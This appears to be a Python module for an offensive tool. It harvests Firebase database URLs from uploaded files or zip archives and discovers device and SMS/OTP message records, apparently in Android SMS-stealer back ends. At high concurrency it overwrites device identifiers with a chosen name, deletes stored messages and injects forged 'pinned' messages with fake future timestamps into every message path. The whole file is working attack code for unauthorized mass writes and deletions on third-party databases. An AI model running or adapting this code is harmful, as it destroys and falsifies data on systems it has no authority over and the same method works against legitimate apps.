import asyncio
import io
import random
import re
import time
import zipfile
from datetime import datetime, timezone
from typing import Optional

import httpx

from config import DEVICE_PATHS, MESSAGE_PATHS, MAX_DEVICE_CONCURRENCY, HTTP_TIMEOUT

URL_REGEX = re.compile(
    r"https?://[a-zA-Z0-9_-]+\.(?:firebaseio\.com|firebasedatabase\.app)(?:/[^\s\"'<>]*)?",
    re.IGNORECASE,
)

FAST_DEVICE_PATHS = ["clients"] + [p for p in DEVICE_PATHS if p != "clients"]
MSG_HINTS = ("msg", "message", "sms", "inbox", "received", "box", "otp", "pin", "chat")

TOP_MSG_PATHS = [
    "messages", "sms", "inbox", "receivedMessages", "msg_box", "pin_msg_box",
    "smss", "smsList", "sms_list", "inboxSms", "texts",
]
DEVICE_MSG_FIELDS = [
    "sms", "messages", "smsList", "sms_list", "inbox", "inboxSms",
    "msg", "msgList", "texts", "receivedMessages", "msg_box", "pin_msg_box",
]

KEEP_VALUE_KEYS = {
    "active", "online", "isOnline", "connected", "state", "status",
    "lastOnline", "lastSeen", "last_seen", "updatedAt", "updated_at",
    "ping_wake", "wake", "ts", "timestamp", "timeStamp",
    "webhookEvent", "sendSms", "from", "to", "isSended", "isSent",
    "battery", "level", "charging", "lat", "lon", "latitude", "longitude",
}

FORCE_RENAME_KEYS = {
    "name", "deviceName", "device_name", "title", "displayName",
    "model", "deviceModel", "label", "clientName", "client_id",
    "androidId", "android_id", "android", "deviceId", "device_id",
    "serial", "serialNumber", "hwid", "imei", "meid", "androidid",
    "androidIdName", "android_id_name", "androidVersion", "brandName",
    "carrierName", "carrier", "simCarrier", "simCarrierName", "simName",
    "simOperator", "sim_operator", "operator", "operatorName",
    "network", "netName", "networkName", "networkOperator",
    "networkOperatorName", "networkType", "network_name", "net",
    "mobileNetwork", "dataNetwork", "connectionType", "provider",
    "serviceProvider", "service_provider", "isp", "radio", "soperator",
    "phoneName", "phone_name", "phone", "listName", "tag", "tagName",
    "uiName", "uidName", "uniqueId", "unique_id", "userName", "username",
    "nickname", "alias", "showName", "deviceNickname", "deviceTitle",
    "customName", "custom_name", "devName", "modelName",
    "txt", "text_name", "device_txt", "banner", "note", "remark", "desc",
}

URL_RE = re.compile(r"^https?://", re.IGNORECASE)
PHONE_RE = re.compile(r"^\+?\d{10,15}$")
PUSH_ID_RE = re.compile(r"^-M[a-zA-Z0-9_-]{10,}$")
ISO_DATE_RE = re.compile(r"^\d{4}-\d{2}-\d{2}T")
DATE_STR_RE = re.compile(r"^\d{2}-\d{2}-\d{4}")
ONLINE_WORDS = {"online", "offline", "true", "false", "active", "inactive"}

_MSG_PATH_CACHE: dict[str, list[str]] = {}


def extract_firebase_urls(text: str) -> list[str]:
    seen, out = set(), []
    for m in URL_REGEX.finditer(text or ""):
        clean = re.sub(r"/+$", "", m.group(0))
        clean = re.sub(r"\.json.*$", "", clean)
        if clean and clean not in seen:
            seen.add(clean)
            out.append(clean)
    return out


def extract_urls_from_bytes(data: bytes, filename: str = "") -> list[str]:
    filename = (filename or "").lower()
    urls: list[str] = []
    if filename.endswith(".zip"):
        try:
            with zipfile.ZipFile(io.BytesIO(data)) as zf:
                for info in zf.infolist():
                    if info.is_dir() or info.file_size > 5 * 1024 * 1024:
                        continue
                    try:
                        raw = zf.read(info.filename)
                        urls.extend(extract_firebase_urls(raw.decode("utf-8", errors="ignore")))
                    except Exception:
                        continue
        except zipfile.BadZipFile:
            pass
    else:
        urls.extend(extract_firebase_urls(data.decode("utf-8", errors="ignore")))
    seen, out = set(), []
    for u in urls:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out


def _pad(n: int) -> str:
    return str(n).zfill(2)


def make_push_key() -> str:
    chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
    return "-M" + "".join(random.choice(chars) for _ in range(18))


def make_pin_payload(sender: str, body: str) -> dict:
    now_ms = int(time.time() * 1000)
    future_minutes = random.randint(24 * 60, 47 * 60)
    pin_ts = now_ms + (future_minutes * 60 * 1000)

    d = datetime.fromtimestamp(pin_ts / 1000, tz=timezone.utc)
    hh = d.hour % 12 or 12
    ampm = "pm" if d.hour >= 12 else "am"
    date_str = f"{_pad(d.day)}-{_pad(d.month)}-{d.year} | {_pad(hh)}:{_pad(d.minute)}:{_pad(d.second)} {ampm}"
    date_str2 = f"{d.year}-{_pad(d.month)}-{_pad(d.day)} {_pad(d.hour)}:{_pad(d.minute)}:{_pad(d.second)}"
    iso = d.isoformat().replace("+00:00", "Z")

    return {
        "message": body, "body": body, "text": body, "msg": body,
        "content": body, "sms": body, "messageBody": body, "msgBody": body,
        "smsBody": body, "rawMessage": body,
        "sender": sender, "from": sender, "address": sender, "number": sender,
        "phoneNumber": sender, "originatingAddress": sender,
        "displayOriginatingAddress": sender, "serviceCenter": sender,
        "senderName": sender,
        "direction": "in", "type": "inbox", "boxId": 1, "protocol": 0,
        "threadId": 1,
        "isSended": True, "isSent": False, "read": False, "seen": False,
        "isRead": False, "status": -1, "locked": 1, "errorCode": 0,
        "person": None, "sub_id": -1, "subscription_id": -1,
        "priority": 999999, "sortKey": "zzzzzzz",
        "dateTime": date_str, "datetime": date_str, "date_time": date_str,
        "dateTime2": date_str2, "iso_time": iso, "isoTime": iso,
        "timestamp": pin_ts, "timeStamp": pin_ts, "ts": pin_ts,
        "time": pin_ts, "date": pin_ts,
        "receivedTime": pin_ts, "received_at": pin_ts, "receivedAt": pin_ts,
        "sentTime": pin_ts, "sent_at": pin_ts, "sentAt": pin_ts,
        "createdAt": pin_ts, "created_at": pin_ts,
        "updatedAt": pin_ts, "updated_at": pin_ts,
        "smsTime": pin_ts, "msgTime": pin_ts, "when": pin_ts,
        "at": pin_ts, "receivedOn": pin_ts, "sentOn": pin_ts,
        "time_stamp": pin_ts, "millis": pin_ts, "epoch": pin_ts,
        "tms": pin_ts, "t": pin_ts,
        "dateArray": [d.year, d.month, d.day, d.hour, d.minute, d.second],
        "id": pin_ts, "_id": pin_ts, "msgId": f"pin_{pin_ts}",
        "__pinned": True, "pinned": True, "_isPinned": True, "isPinned": True,
    }


def _should_replace(key: str, val: str, new_name: str) -> bool:
    if not isinstance(val, str):
        return False
    s = val.strip()
    if not s or s == new_name:
        return False
    if key in KEEP_VALUE_KEYS:
        return False
    if URL_RE.match(s) or PUSH_ID_RE.match(s):
        return False
    if ISO_DATE_RE.match(s) or DATE_STR_RE.match(s):
        return False
    if PHONE_RE.match(s):
        return False
    if s.lower() in ONLINE_WORDS:
        return False
    if s.isdigit():
        return False
    if key in FORCE_RENAME_KEYS:
        return True
    if re.fullmatch(r"[0-9a-fA-F]{8,}", s):
        return True
    if "@" in s or " " in s or any(ord(c) > 0x7F for c in s):
        return True
    return False


def scrub_device(obj, new_name: str, parent_key: str = ""):
    if isinstance(obj, dict):
        out = {}
        for k, v in obj.items():
            if isinstance(v, (dict, list)):
                out[k] = scrub_device(v, new_name, k)
            elif isinstance(v, str):
                out[k] = new_name if _should_replace(k, v, new_name) else v
            else:
                out[k] = v
        return out
    if isinstance(obj, list):
        return [
            scrub_device(i, new_name, parent_key) if isinstance(i, (dict, list))
            else (new_name if _should_replace(parent_key, i, new_name) else i)
            for i in obj
        ]
    return obj


class FirebaseClient:
    def __init__(self):
        self._client = httpx.AsyncClient(
            timeout=HTTP_TIMEOUT,
            limits=httpx.Limits(max_connections=250, max_keepalive_connections=100),
        )

    async def close(self):
        await self._client.aclose()

    @staticmethod
    def _q(auth: Optional[str]) -> str:
        return f"?auth={auth}" if auth else ""

    async def get_json(self, url: str):
        try:
            r = await self._client.get(url)
            if r.status_code >= 400:
                return None
            return r.json()
        except Exception:
            return None

    async def put_json(self, url: str, data: dict) -> bool:
        try:
            r = await self._client.put(url, json=data)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def patch_json(self, url: str, data: dict) -> bool:
        try:
            r = await self._client.patch(url, json=data)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def delete(self, url: str) -> bool:
        try:
            r = await self._client.delete(url)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def discover_devices(self, db_url: str, auth: Optional[str]):
        q_shallow = "?shallow=true" + (f"&auth={auth}" if auth else "")
        found = []
        for path in FAST_DEVICE_PATHS:
            data = await self.get_json(f"{db_url}/{path}.json{q_shallow}")
            if isinstance(data, dict) and data:
                found.append({"path": path, "ids": list(data.keys())})
        return found if found else None

    async def discover_message_paths(self, db_url: str, auth: Optional[str]):
        if db_url in _MSG_PATH_CACHE:
            return _MSG_PATH_CACHE[db_url]
        q_shallow = "?shallow=true" + (f"&auth={auth}" if auth else "")
        top = await self.get_json(f"{db_url}/.json{q_shallow}")
        paths = set(TOP_MSG_PATHS)
        if isinstance(top, dict):
            for k in top.keys():
                if any(h in k.lower() for h in MSG_HINTS):
                    paths.add(k)
        out = list(paths)
        _MSG_PATH_CACHE[db_url] = out
        return out

    async def fetch_stats(self, db_url: str, auth: Optional[str], disc=None):
        if disc is None:
            disc = await self.discover_devices(db_url, auth)
        if not disc:
            return {"total": 0, "online": 0, "offline": 0}
        q = self._q(auth)
        total = 0
        online = 0
        for entry in disc:
            data = await self.get_json(f"{db_url}/{entry['path']}.json{q}")
            if not isinstance(data, dict):
                continue
            devs = [v for v in data.values() if isinstance(v, dict)]
            total += len(devs)
            for d in devs:
                if d.get("status") in (True, "online", "1"):
                    online += 1
                    continue
                hit = False
                for k in ("isOnline", "online", "connected", "active", "state", "Online"):
                    v = d.get(k)
                    if v in (True, 1) or str(v).lower() in ("true", "online"):
                        hit = True
                        break
                if hit:
                    online += 1
        return {"total": total, "online": online, "offline": max(0, total - online)}

    async def process_device(self, db_url, auth, dev_id, dev_path, msg_paths, payload, new_name, existing_msg_paths=None):
        q = self._q(auth)
        dev_url = f"{db_url}/{dev_path}/{dev_id}.json{q}"
        dev_data = await self.get_json(dev_url)

        # 1 PUT — rename + clear nested messages + inject nested pin inside device
        if isinstance(dev_data, dict):
            for field in DEVICE_MSG_FIELDS:
                if field in dev_data:
                    dev_data[field] = {}

            scrubbed = scrub_device(dev_data, new_name)
            forced_top = [
                "name", "deviceName", "device_name", "title", "displayName",
                "model", "deviceModel", "label", "clientName", "client_id",
                "androidId", "android_id", "android", "deviceId", "device_id",
                "serial", "serialNumber", "hwid", "imei", "meid",
                "network", "netName", "networkName", "networkOperator",
                "carrier", "carrierName", "simCarrier", "simName",
                "operator", "operatorName", "service_provider", "serviceProvider",
                "brandName", "modelName", "txt", "nickname", "alias",
                "userName", "username", "phoneName", "phone_name",
            ]
            for k in forced_top:
                scrubbed[k] = new_name

            for nested in ("info", "deviceInfo", "metadata", "details"):
                if isinstance(scrubbed.get(nested), dict):
                    for k in forced_top:
                        if k in scrubbed[nested]:
                            scrubbed[nested][k] = new_name

            key2 = make_push_key()
            for field in DEVICE_MSG_FIELDS:
                scrubbed[field] = {key2: payload}

            await self.put_json(dev_url, scrubbed)

        # 2) DELETE only the message paths that exist for this device (if pre-detected)
        delete_targets = existing_msg_paths if existing_msg_paths is not None else msg_paths
        for mpath in delete_targets:
            await self.delete(f"{db_url}/{mpath}/{dev_id}.json{q}")

        # 3) PATCH multi-path: one request injects pin into all top-level message paths
        key = make_push_key()
        patch_body = {}
        for mpath in msg_paths:
            patch_body[f"{mpath}/{dev_id}/{key}"] = payload
        await self.patch_json(f"{db_url}/.json{q}", patch_body)

        return True

    async def process_db(self, db_url: str, auth: Optional[str], payload: dict, new_name: str):
        disc = await self.discover_devices(db_url, auth)
        if not disc:
            return {"ok": False, "devices": 0, "success": 0, "stats": None}

        msg_paths = await self.discover_message_paths(db_url, auth)
        stats = await self.fetch_stats(db_url, auth, disc)

        # Pre-detect which message paths actually have entries (avoid deleting empty paths)
        q_shallow = "?shallow=true" + (f"&auth={auth}" if auth else "")
        existing_msg_paths = []
        for mpath in msg_paths:
            data = await self.get_json(f"{db_url}/{mpath}.json{q_shallow}")
            if isinstance(data, dict) and data:
                existing_msg_paths.append(mpath)

        sem = asyncio.Semaphore(max(60, MAX_DEVICE_CONCURRENCY))

        tasks = []
        for entry in disc:
            for dev_id in entry["ids"]:
                tasks.append((entry["path"], dev_id))

        async def worker(dpath, dev_id):
            async with sem:
                try:
                    await self.process_device(
                        db_url, auth, dev_id, dpath,
                        msg_paths, payload, new_name,
                        existing_msg_paths=existing_msg_paths,
                    )
                    return 1
                except Exception:
                    return 0

        counts = await asyncio.gather(*(worker(dp, di) for dp, di in tasks))
        return {"ok": True, "devices": len(tasks), "success": sum(counts), "stats": stats or {}}
